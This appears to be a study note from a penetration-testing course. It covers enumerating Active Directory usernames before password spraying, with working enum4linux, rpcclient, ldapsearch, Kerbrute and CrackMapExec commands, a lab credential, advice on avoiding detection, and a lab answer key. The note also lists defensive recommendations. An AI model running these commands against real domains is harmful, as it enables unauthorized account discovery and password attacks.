---
tags:
  - cpts
  - active-directory
  - password-spraying
  - user-enumeration
  - kerbrute
  - ldap
  - osint
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 📝 Password Spraying - Making a Target User List

> [!ABSTRACT] Overview
> Creating an accurate and comprehensive user list is the foundation of successful password spraying attacks. This process involves gathering valid domain usernames through various enumeration techniques, while respecting account lockout policies to avoid disrupting operations or triggering alerts.

> [!INFO] Why User Enumeration Matters
> **Attack Prerequisites:**
> - **Valid Target List:** Password spraying requires accurate usernames to be effective.
> - **Lockout Avoidance:** Must avoid triggering account lockouts by monitoring `badpwdcount`.
> - **Efficiency:** Larger, accurate lists improve success rates.
> - **Stealth:** Some methods generate significantly fewer logs than others.
> 
> **Critical Considerations:**
> - **Password Policy:** Must be known *before* spraying.
> - **Account Monitoring:** Track `badpwdcount` values to avoid locking out users.
> - **Documentation:** Log all activities for client reference and reporting.
> - **Timing:** Coordinate attempts based on lockout observation windows.

---

## 🔓 SMB NULL Session Enumeration

> [!EXAMPLE] enum4linux - User Enumeration
> If SMB NULL sessions are permitted, `enum4linux` can quickly extract the user list.
> ```bash
> # Extract clean username list
> enum4linux -U 172.16.5.5 | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]" > valid_users.txt
> ```
> 
> **Example Output:**
> ```text
> administrator
> guest
> krbtgt
> lab_adm
> htb-student
> avazquez
> pfalcon
> sgage
> ```

> [!EXAMPLE] rpcclient - User Enumeration
> ```bash
> # Connect with NULL session
> rpcclient -U "" -N 172.16.5.5
> 
> # Enumerate domain users
> rpcclient $> enumdomusers
> ```
> 
> **Example Output:**
> ```text
> user:[administrator] rid:[0x1f4]
> user:[guest] rid:[0x1f5]
> user:[krbtgt] rid:[0x1f6]
> user:[lab_adm] rid:[0x3e9]
> user:[htb-student] rid:[0x457]
> user:[avazquez] rid:[0x458]
> ```

> [!ATTENTION] CrackMapExec - Enhanced User Info & OPSEC
> CME provides crucial OPSEC data: the `badpwdcount` (failed login attempts). This helps you identify accounts that are close to the lockout threshold so you can *exclude* them from your spray.
> ```bash
> # Get users with bad password count tracking
> crackmapexec smb 172.16.5.5 --users
> ```
> 
> **Example Output:**
> ```text
> SMB  172.16.5.5  445  ACADEMY-EA-DC01  INLANEFREIGHT.LOCAL\administrator  badpwdcount: 0   baddpwdtime: 2022-01-10 13:23:09
> SMB  172.16.5.5  445  ACADEMY-EA-DC01  INLANEFREIGHT.LOCAL\htb-student    badpwdcount: 0   baddpwdtime: 2022-02-22 14:48:26
> SMB  172.16.5.5  445  ACADEMY-EA-DC01  INLANEFREIGHT.LOCAL\avazquez       badpwdcount: 20  baddpwdtime: 2022-02-17 22:59:22
> ```
> *⚠️ Warning: `avazquez` has 20 failed attempts. Do NOT include this user in your password spray, or you will lock their account!*

---

## 🌐 LDAP Anonymous Bind Enumeration

> [!EXAMPLE] ldapsearch - LDAP Queries
> If LDAP anonymous binding is enabled, you can query the domain naming context directly.
> ```bash
> # Get users via LDAP (modern syntax)
> ldapsearch -H ldap://172.16.5.5 -x -b "DC=INLANEFREIGHT,DC=LOCAL" -s sub "(&(objectclass=user))" | grep sAMAccountName: | cut -f2 -d" "
> ```

> [!EXAMPLE] windapsearch - User-Friendly LDAP
> ```bash
> # Anonymous LDAP enumeration
> ./windapsearch.py --dc-ip 172.16.5.5 -u "" -U
> ```
> 
> **Example Output:**
> ```text
> [+] No username provided. Will try anonymous bind.
> [+] Using Domain Controller at: 172.16.5.5
> [+] Attempting bind
> [+] ...success! Binded as: None
> 
> [+] Enumerating all AD users
> [+] Found 2906 users: 
> 
> cn: Annie Vazquez
> userPrincipalName: avazquez@inlanefreight.local
> 
> cn: Paul Falcon
> userPrincipalName: pfalcon@inlanefreight.local
> ```

---

## 🎫 Kerbrute User Enumeration

> [!ATTENTION] Kerberos Pre-Authentication Method (The Gold Standard)
> **Key Advantages:**
> - **Fast:** Much faster than SMB/LDAP-based methods.
> - **Stealthy:** **Does NOT generate Event ID 4625 (Account Logon Failed).** It only generates Event ID 4768 (Kerberos Pre-Auth Failed), which is much less monitored.
> - **No Lockouts:** Username enumeration via Kerberos pre-auth does *not* count toward the account lockout threshold.
> - **Large Scale:** Can test tens of thousands of usernames in seconds.
> 
> **How It Works:**
> 1. Sends AS-REQ (TGT requests) without Kerberos Pre-Authentication.
> 2. **KDC_ERR_C_PRINCIPAL_UNKNOWN** = Invalid username.
> 3. **KDC_ERR_PREAUTH_REQUIRED** = Valid username exists!

> [!EXAMPLE] Kerbrute Commands
> ```bash
> # Basic user enumeration
> kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt
> 
> # Save results to file
> kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt -o valid_users.txt
> ```

> [!QUOTE] Example Kerbrute Output
> ```text
> 2022/02/17 22:16:11 >  Using KDC(s):
> 2022/02/17 22:16:11 >  	172.16.5.5:88
> 
> 2022/02/17 22:16:11 >  [+] VALID USERNAME:	 jjones@inlanefreight.local
> 2022/02/17 22:16:11 >  [+] VALID USERNAME:	 sbrown@inlanefreight.local
> 2022/02/17 22:16:11 >  [+] VALID USERNAME:	 tjohnson@inlanefreight.local
> 2022/02/17 22:16:11 >  [+] VALID USERNAME:	 asanchez@inlanefreight.local
> 
> 2022/02/17 22:16:23 >  Done! Tested 48705 usernames (56 valid) in 12.315 seconds
> ```
> 
> **Performance Metrics:** ~3,950 usernames/second testing rate.

---

## 🔑 Credentialed User Enumeration

> [!EXAMPLE] CrackMapExec with Valid Credentials
> If you already have a foothold (e.g., via LLMNR poisoning), use valid credentials to get the most accurate and detailed list.
> ```bash
> crackmapexec smb 172.16.5.5 -u htb-student -p Academy_student_AD! --users
> ```
> **Enhanced Information:** Complete user list access, account status (enabled/disabled), `badpwdcount` tracking, and last bad password attempt timestamps.

---

## 📋 Username List Sources & OSINT

> [!INFO] External Intelligence Gathering
> Before attacking, you need a list of *potential* usernames to feed into Kerbrute.
> - **LinkedIn Username Generation:** Tools like `linkedin2username` scrape employee names and generate permutations.
> - **Email Harvesting:** `theHarvester` finds corporate emails (`john.smith@company.com` -> `john.smith`).
> - **Statistical Username Lists:** The `statistically-likely-usernames` GitHub repo provides massive lists based on common naming conventions.

> [!CHECK] Common Username Format Patterns
> | **Format** | **Example** | **Description** |
> |---|---|---|
> | `flast` | `jsmith` | First initial + last name (Very common in enterprise) |
> | `firstlast` | `johnsmith` | Full first + last name |
> | `first.last` | `john.smith` | First + dot + last |
> | `lastfirst` | `smithjohn` | Last + first name |
> | `f.last` | `j.smith` | First initial + dot + last |

---

## 📊 Enumeration Method Comparison

> [!CHECK] Tool & Method Matrix
> | **Method** | **Speed** | **Stealth** | **Accuracy** | **Requirements** | **Event Generation** |
> |---|---|---|---|---|---|
> | **SMB NULL Session** | Medium | Medium | High | Legacy misconfiguration | Event ID 4624/4625 |
> | **LDAP Anonymous** | Medium | Medium | High | Anonymous bind enabled | Minimal events |
> | **Kerbrute** | **Fast** | **High** | Medium | Network access to DC (88) | **Event ID 4768 only** |
> | **Credentialed (CME)**| Fast | Low | High | Valid domain credentials | Normal auth events |

---

## 🎯 HTB Academy Lab Walkthrough

> [!SUCCESS] Lab Question & Solution
> **Question:** *"Enumerate valid usernames using Kerbrute and the wordlist located at `/opt/jsmith.txt` on the ATTACK01 host. How many valid usernames can we enumerate with just this wordlist from an unauthenticated standpoint?"*
> 
> **Step 1: Connect & Verify Wordlist**
> ```bash
> ssh htb-student@10.129.54.201
> ls -la /opt/jsmith.txt
> wc -l /opt/jsmith.txt # Should show ~48,705 lines
> ```
> 
> **Step 2: Run Kerbrute User Enumeration**
> ```bash
> kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt -o valid_users.txt
> ```
> 
> **Step 3: Count Valid Users**
> ```bash
> grep "VALID USERNAME" valid_users.txt | wc -l
> # Or read the final summary line from Kerbrute output
> ```
> 
> **Expected Output:**
> ```text
> Done! Tested 48705 usernames (56 valid) in 12.315 seconds
> ```
> 
> **✅ Answer:** `56`

> [!EXAMPLE] Bonus: Extract Clean Username List
> ```bash
> # Extract just the usernames and strip the domain
> grep "VALID USERNAME" valid_users.txt | awk '{print $4}' | cut -d'@' -f1 > clean_usernames.txt
> ```

---

## 🛡️ Security Considerations & Detection

> [!CAUTION] Event ID Monitoring & OPSEC
> | **Event ID** | **Description** | **Generated By** | **OPSEC Impact** |
> |---|---|---|---|
> | **4768** | Kerberos TGT requested (Pre-auth failed) | Kerbrute enumeration | **Low** (High volume, often ignored) |
> | **4625** | Account logon failed | SMB/RDP/CME auth failures | **High** (Triggers SIEM alerts) |
> | **4624** | Account logon successful | Successful authentication | Normal |
> | **4740** | Account locked out | Too many failed attempts | **Critical** (Immediate investigation) |

> [!INFO] Defensive Recommendations
> - **Monitor Kerberos events:** Look for high volumes of Event ID 4768 from a single source IP.
> - **Implement account lockout policies:** Balance security with helpdesk load (e.g., 5 attempts, 30 min lockout).
> - **Use honey accounts:** Create fake users to detect enumeration and spraying attempts.
> - **Disable SMB NULL sessions and LDAP anonymous binds.**

---

## ⚡ Quick Reference Commands

> [!EXAMPLE] Unauthenticated Methods Cheatsheet
> ```bash
> # SMB NULL Session (enum4linux)
> enum4linux -U DC_IP | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]"
> 
> # SMB NULL Session (rpcclient)
> rpcclient -U "" -N DC_IP # then type: enumdomusers
> 
> # LDAP Anonymous
> ldapsearch -H ldap://DC_IP -x -b "DC=domain,DC=local" -s sub "(&(objectclass=user))" | grep sAMAccountName
> 
> # Kerbrute (Best for Stealth/Speed)
> kerbrute userenum -d domain.local --dc DC_IP wordlist.txt -o output.txt
> ```

> [!EXAMPLE] Credentialed Methods Cheatsheet
> ```bash
> # CrackMapExec with creds (Check badpwdcount!)
> crackmapexec smb DC_IP -u username -p password --users
> 
> # PowerView (from Windows)
> Import-Module .\PowerView.ps1
> Get-DomainUser | Select samaccountname, badpwdcount
> ```

---

## 🔑 Key Takeaways

> [!TLDR] Summary & Best Practices
> **Enumeration Best Practices:**
> - **Multiple Methods:** Use various techniques for comprehensive coverage (Kerbrute + LDAP).
> - **Stealth Priority:** Always prefer **Kerbrute** for large-scale, unauthenticated enumeration to avoid Event ID 4625.
> - **Validation:** Cross-reference results and check `badpwdcount` before spraying.
> 
> **⚠️ Critical Warnings:**
> - **Monitor Bad Password Counts:** *Never* spray an account that is already near the lockout threshold.
> - **Respect Lockout Policies:** Always confirm the policy before launching a spray.
> - **Event Generation:** Understand what logs your methods create. SMB spraying is noisy; Kerberos pre-auth is quiet.
> 
> **Next Steps After User Enumeration:**
> 1. **Password Policy Review:** Confirm lockout thresholds and complexity requirements.
> 2. **Target List Refinement:** Remove high-risk accounts (e.g., Domain Admins, service accounts, accounts with high `badpwdcount`).
> 3. **Password List Creation:** Build targeted wordlists based on company name, year, and complexity rules.
> 4. **Spray Planning:** Schedule attempts (e.g., 3 attempts every 35 minutes) to stay safely under the lockout threshold.